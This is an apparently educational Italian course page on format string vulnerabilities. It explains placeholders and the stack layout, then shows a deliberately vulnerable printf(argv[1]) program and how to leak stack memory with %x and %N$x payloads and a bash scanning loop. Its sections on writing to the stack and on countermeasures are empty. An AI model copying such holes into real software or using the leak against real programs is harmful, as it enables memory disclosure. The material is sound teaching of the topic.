# Format String bugs
| [Torna su](/binary-vulnerabilities/README.md)|
|------------------------------|
> **Prerequisiti**
>
> [Assunzioni del corso](/Assumptions.md)
>
> [Assembly x86](/x86/x86_ISA.md)
> 
> [ABI](/x86/x86_ABI.md)
> 
> [Binari ELF](/x86/abi/ELFs.md)
>
> [Chiamata di funzione _cdecl](/x86/abi/FunctionCall.md)
>
> [Debugging](/x86/Debugging.md)
>
> [Buffer overflows](./StackSmashing.md)

## Introduzione

La **Format String** è la stringa che definisce come formattare un output che include delle variabili (un output "variabilizzato"): nell'esempio sotto, "%x %d AAA\n" è la format string:
```
#include <stdio.h>
void main () {
int i = 10;
printf("%x %d AAA\n", i, i);
}
```
L'elenco dei **segnaposto** è il seguente:
- `%d` o `%i` decimale
- `%u` decimal senza segno
- `%o` unsigned octal, numero composto solo da cifre da 0 a 7 e non può essere negativo
- `%X` o `%x` esadecimale senza segno
- `%c` carattere
- `%s` stringa (char*), stampa finché non trova \0

La format string è usata in tutte le funzioni di stampa, quindi oltre `printf` anche `fprintf`, `sprintf`, `snprintf`...

Consideriamo (ma vale anche per tutte le funzioni di print) la funzione `snprint`, progettata appunto per non essere vulnerabile ai buffer overflows:
> snprintf(char *BUFFER_IN_CUI_STAMPARE, size_t SIZE_DEL_BUFFER, const char *FORMAT_STRING, arg1, arg2, ...)

Durante l'esecuzione, il comportamento usuale è quello della classica chiamata di funzione: i parametri vengono pushati sullo stack da destra a sinistra e viene eseguita la chiamata. Quindi lo stack sarà come segue:
```
snprintf(buf, 250, "%i %i %i", a, b, c);
```
```
INDIRIZZI ALTI

|----------------------| 
|          c           | %i
|----------------------| 
|          b           | %i
|----------------------| 
|          a           | %i
|----------------------|
|      *"%i %i %i"     |
|----------------------|
|         250          |
|----------------------|
|         *buf         |
|----------------------| 

INDIRIZZI BASSI
```
In questo esempio, è stata dichiarata una forma string con 3 argomenti, quindi `snprintf` si aspetta 3 valori interi sullo stack, e infatti leggerà questi.

Vediamo ora:
```
snprintf(buf, 250, "%x %x %x");
```
```
INDIRIZZI ALTI

|----------------------| 
|          roba        | %x
|----------------------| 
|          roba        | %x
|----------------------| 
|          roba        | %x
|----------------------|
|      *"%x %x %x"     |
|----------------------|
|         250          |
|----------------------|
|         *buf         |
|----------------------| 

INDIRIZZI BASSI
```
Anche in questo esempio `snprintf` andrà a leggere i 3 argomenti pushati sullo stack a causa di come è definita la format string, peccato che questi siano il contenuto di quello che già c'era sullo stack! Di fatto stiamo printando il contenuto attuale dello stack (printando in esadecimale abbiamo esattamente il contenuto della memoria).

> **Nota bene**: qual è la posizione di buffer? **_Dipende dal programma_**: .data, .bss, stack o heap

> **Nota bene**: qual è la posizione della format string? **_Dipende dal programma_**:
> - se viene dichiarata come stringa letterale nel codice: .rodata
> - se viene dichiarata come contenuto di una variabile locale: stack
> - se viene passata come input di una scanf per essere salvata come variabile locale: stack
> - se viene passata tramite argv[]: stack, nella parte finale (indirizzi alti) caricata a runtime
> - se viene dichiarata come variabile globale: .data

## Leggere lo stack
Consideriamo il codice:
```
#include <stdio.h>

int main (int argc, char* argv[]) {
        printf(argv[1]);
        return 0;
}

```
La format string è sullo stack. Possiamo passare a questo codice una forma string che vada a leggere "indietro sullo stack" finché non ritroviamo la format string stessa! (instanziata all'inizio in argv[]) riconoscendola come flag:
```
$ ./vuln "AAAA %x %x ... %x"
buffer: AAAA b7ff0ae0 b7ffddfd ... 41414141
# senso di lettura: indirizzi bassi --> indirizzi alti
# 41414141 è AAAA in esadecimale
```
Ho messo tanti segnaposto quanti ne bastano per raggiungere la format string salvata sullo stack (che riconosco dal valore esadecimale). Ho di fatto stampato tutto lo stato dello stack. Graficamente:
```
INDIRIZZI ALTI

|----------------------| 
|        %x%x%x%x      | 
|----------------------| <--------------| qua, cosi che stampi anche 41414141
|          AAAA        |                |
|----------------------| <-------|      |
|          roba        | %x      |      |
|----------------------|         |      |
|          ...         |         |      |
|----------------------|         |      | fino a
|          roba        | %x      |      |
|----------------------|         |      |
|          roba        | %x      |      |  
|----------------------|         |      | lettura da qua
| *"AAAA %x %x ... %x" |         |      
|----------------------|---------|

INDIRIZZI BASSI
```
Un metodo piu efficace è usare il segnaposto `%N$x` (**_stampa solo la N variabile nel formato `%x`_**) (è proprio parte del C):
```
$ ./vuln "%x %x %x"
b7ff0590 804849b b7fd5ff4

$ ./vuln "%3\$x" 
b7fd5ff4
```
Infine, con un semplice bash script possiamo migliorare la lettura:
```
$ for i in $(seq 1 150); do   echo -e "$i $(./vuln.c.o "AAAB %${i}\$x")"; done

1 AAAB f7fa4e34
2 AAAB 0
3 AAAB f7d98cb9
4 AAAB 2
...
146 AAAB 41006f2e
147 AAAB 20424141
...
```
Nelle righe 146-147, troviamo il flag:

> 146 AAAB **41**006f2e
>
> 147 AAAB 20**424141**
>
> ricorda che **x86 è little endian** e stai leggendo lo stack **dal basso verso l'alto**.

Possiamo usare questa tecnica per fare information leakage e cercare informazioni rilevanti in memoria.

## Scrivere sullo stack

## Contromisure






